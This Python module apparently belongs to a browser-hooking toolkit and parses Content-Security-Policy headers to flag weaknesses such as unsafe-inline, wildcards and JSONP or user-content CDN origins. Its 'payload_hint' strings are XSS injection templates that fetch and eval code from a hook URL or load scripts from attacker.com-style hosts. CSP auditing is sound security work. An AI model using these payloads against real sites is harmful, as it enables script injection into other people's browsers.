"""
CSP header parser and bypass analyzer.

Parses Content-Security-Policy headers into a structured format and
identifies potential bypasses: unsafe-inline, unsafe-eval, overly broad
wildcards, JSONP endpoints on allowed origins, CDN origins that host
user-controlled content.
"""

from __future__ import annotations

import logging
import re
from dataclasses import dataclass, field
from typing import Any
from urllib.parse import urlparse

logger = logging.getLogger("dominate.hooklet.csp_analyzer")

JSONP_ENDPOINTS: dict[str, list[str]] = {
    "accounts.google.com": ["/o/oauth2/revoke?callback="],
    "www.google.com": [
        "/complete/search?client=chrome&q=test&callback=",
        "/jsapi?callback=",
    ],
    "ajax.googleapis.com": ["/ajax/libs/"],
    "cdnjs.cloudflare.com": ["/ajax/libs/"],
    "cdn.jsdelivr.net": ["/npm/"],
    "unpkg.com": ["/"],
    "maps.googleapis.com": ["/maps/api/js?callback="],
    "translate.googleapis.com": ["/translate_a/element.js?cb="],
    "www.googletagmanager.com": ["/gtm.js?id="],
    "www.google-analytics.com": ["/analytics.js"],
    "cse.google.com": ["/cse.js?cx="],
    "apis.google.com": ["/js/api.js"],
    "subdomain.example.com": [],
}

USER_CONTENT_CDNS = {
    "cdn.jsdelivr.net",
    "unpkg.com",
    "cdnjs.cloudflare.com",
    "raw.githubusercontent.com",
    "gist.githubusercontent.com",
    "pastebin.com",
    "ghostbin.com",
    "cdn.statically.io",
    "gitcdn.xyz",
    "rawcdn.githack.com",
    "cdn.skypack.dev",
    "esm.run",
    "esm.sh",
}

DIRECTIVE_ORDER = [
    "default-src", "script-src", "script-src-elem", "script-src-attr",
    "style-src", "style-src-elem", "style-src-attr", "img-src", "font-src",
    "connect-src", "media-src", "object-src", "frame-src", "child-src",
    "worker-src", "manifest-src", "prefetch-src", "navigate-to",
    "form-action", "frame-ancestors", "base-uri", "plugin-types",
    "sandbox", "report-uri", "report-to", "require-trusted-types-for",
    "trusted-types", "upgrade-insecure-requests", "block-all-mixed-content",
]


@dataclass
class CSPBypass:
    directive: str
    technique: str
    description: str
    severity: str  # high, medium, low
    payload_hint: str = ""


@dataclass
class CSPReport:
    raw_header: str
    directives: dict[str, list[str]]
    bypasses: list[CSPBypass] = field(default_factory=list)
    missing_directives: list[str] = field(default_factory=list)
    overall_strength: str = "unknown"


class CSPAnalyzer:
    """Parses and analyzes Content-Security-Policy headers."""

    def parse(self, header: str) -> CSPReport:
        directives = self._parse_directives(header)
        report = CSPReport(raw_header=header, directives=directives)
        report.bypasses = self._find_bypasses(directives)
        report.missing_directives = self._find_missing(directives)
        report.overall_strength = self._rate_strength(report)
        return report

    def _parse_directives(self, header: str) -> dict[str, list[str]]:
        directives: dict[str, list[str]] = {}
        for part in header.split(";"):
            part = part.strip()
            if not part:
                continue
            tokens = part.split()
            if not tokens:
                continue
            name = tokens[0].lower()
            values = tokens[1:]
            directives[name] = values
        return directives

    def _find_bypasses(self, directives: dict[str, list[str]]) -> list[CSPBypass]:
        bypasses: list[CSPBypass] = []

        script_sources = self._effective_script_src(directives)

        if "'unsafe-inline'" in script_sources:
            if not self._has_nonce_or_hash(script_sources):
                bypasses.append(CSPBypass(
                    directive="script-src",
                    technique="unsafe-inline",
                    description="'unsafe-inline' allows arbitrary inline scripts without nonce/hash override",
                    severity="high",
                    payload_hint="<script>fetch('{hook_url}').then(r=>r.text()).then(eval)</script>",
                ))

        if "'unsafe-eval'" in script_sources:
            bypasses.append(CSPBypass(
                directive="script-src",
                technique="unsafe-eval",
                description="'unsafe-eval' allows eval(), new Function(), setTimeout(string), etc.",
                severity="high",
                payload_hint="eval(atob('{b64_payload}'))",
            ))

        for src in script_sources:
            if src.startswith("'"):
                continue

            if src == "*":
                bypasses.append(CSPBypass(
                    directive="script-src",
                    technique="wildcard",
                    description="Wildcard * allows scripts from any origin",
                    severity="high",
                    payload_hint="<script src='{hook_url}'></script>",
                ))
                continue

            if src.startswith("*."):
                bypasses.append(CSPBypass(
                    directive="script-src",
                    technique="broad-wildcard",
                    description=f"Broad wildcard {src} — any subdomain of {src[2:]} can serve scripts",
                    severity="medium",
                ))

            if ":" not in src and "/" not in src:
                domain = src.lstrip("*.")
            else:
                try:
                    parsed = urlparse(src if "://" in src else f"https://{src}")
                    domain = parsed.hostname or src
                except Exception:
                    domain = src

            if domain in JSONP_ENDPOINTS:
                endpoints = JSONP_ENDPOINTS[domain]
                for ep in endpoints:
                    bypasses.append(CSPBypass(
                        directive="script-src",
                        technique="jsonp-bypass",
                        description=f"JSONP endpoint on allowed origin {domain}{ep}",
                        severity="high",
                        payload_hint=f"<script src='https://{domain}{ep}dominate_callback'></script>",
                    ))

            if domain in USER_CONTENT_CDNS:
                bypasses.append(CSPBypass(
                    directive="script-src",
                    technique="user-content-cdn",
                    description=f"{domain} hosts user-uploaded content — attacker can serve own JS",
                    severity="high",
                    payload_hint=f"<script src='https://{domain}/attacker/payload.js'></script>",
                ))

            if src.startswith("data:"):
                bypasses.append(CSPBypass(
                    directive="script-src",
                    technique="data-uri",
                    description="data: URI scheme allows inline script execution via data:text/javascript",
                    severity="high",
                    payload_hint="<script src='data:text/javascript,fetch(\"{hook_url}\").then(r=>r.text()).then(eval)'></script>",
                ))

            if src == "https:":
                bypasses.append(CSPBypass(
                    directive="script-src",
                    technique="scheme-only",
                    description="https: scheme-only source allows scripts from any HTTPS origin",
                    severity="high",
                    payload_hint="<script src='{hook_url}'></script>",
                ))

        base_uri = directives.get("base-uri", [])
        if not base_uri or "*" in base_uri or "'none'" not in base_uri:
            if "base-uri" not in directives:
                bypasses.append(CSPBypass(
                    directive="base-uri",
                    technique="missing-base-uri",
                    description="No base-uri directive — <base> tag injection can redirect relative script loads",
                    severity="medium",
                    payload_hint="<base href='https://attacker.com/'>",
                ))

        object_src = directives.get("object-src", directives.get("default-src", []))
        if not object_src or ("'none'" not in object_src and "*" in object_src):
            bypasses.append(CSPBypass(
                directive="object-src",
                technique="permissive-object-src",
                description="object-src allows plugin-based script execution (Flash, Java applets)",
                severity="medium",
            ))

        if "script-src-elem" in directives and "script-src" not in directives:
            bypasses.append(CSPBypass(
                directive="script-src-elem",
                technique="missing-script-src-attr",
                description="script-src-elem without script-src — event handlers may fall back to default-src",
                severity="medium",
                payload_hint="<div onmouseover=\"fetch('{hook_url}').then(r=>r.text()).then(eval)\">",
            ))

        return bypasses

    def _effective_script_src(self, directives: dict[str, list[str]]) -> list[str]:
        if "script-src" in directives:
            return directives["script-src"]
        if "default-src" in directives:
            return directives["default-src"]
        return ["*"]

    def _has_nonce_or_hash(self, sources: list[str]) -> bool:
        for s in sources:
            if s.startswith("'nonce-") or s.startswith("'sha256-") or s.startswith("'sha384-") or s.startswith("'sha512-"):
                return True
        return False

    def _find_missing(self, directives: dict[str, list[str]]) -> list[str]:
        critical = [
            "default-src", "script-src", "object-src", "base-uri",
            "frame-ancestors", "form-action",
        ]
        return [d for d in critical if d not in directives]

    def _rate_strength(self, report: CSPReport) -> str:
        high_count = sum(1 for b in report.bypasses if b.severity == "high")
        if high_count >= 3:
            return "weak"
        if high_count >= 1:
            return "moderate"
        if report.bypasses:
            return "fair"
        if report.missing_directives:
            return "good"
        return "strong"

    def to_dict(self, report: CSPReport) -> dict[str, Any]:
        return {
            "raw_header": report.raw_header,
            "directives": report.directives,
            "bypasses": [
                {
                    "directive": b.directive,
                    "technique": b.technique,
                    "description": b.description,
                    "severity": b.severity,
                    "payload_hint": b.payload_hint,
                }
                for b in report.bypasses
            ],
            "missing_directives": report.missing_directives,
            "overall_strength": report.overall_strength,
        }


def parse_csp(header: str) -> dict[str, Any]:
    """Convenience function: parse and analyze a CSP header."""
    analyzer = CSPAnalyzer()
    report = analyzer.parse(header)
    return analyzer.to_dict(report)
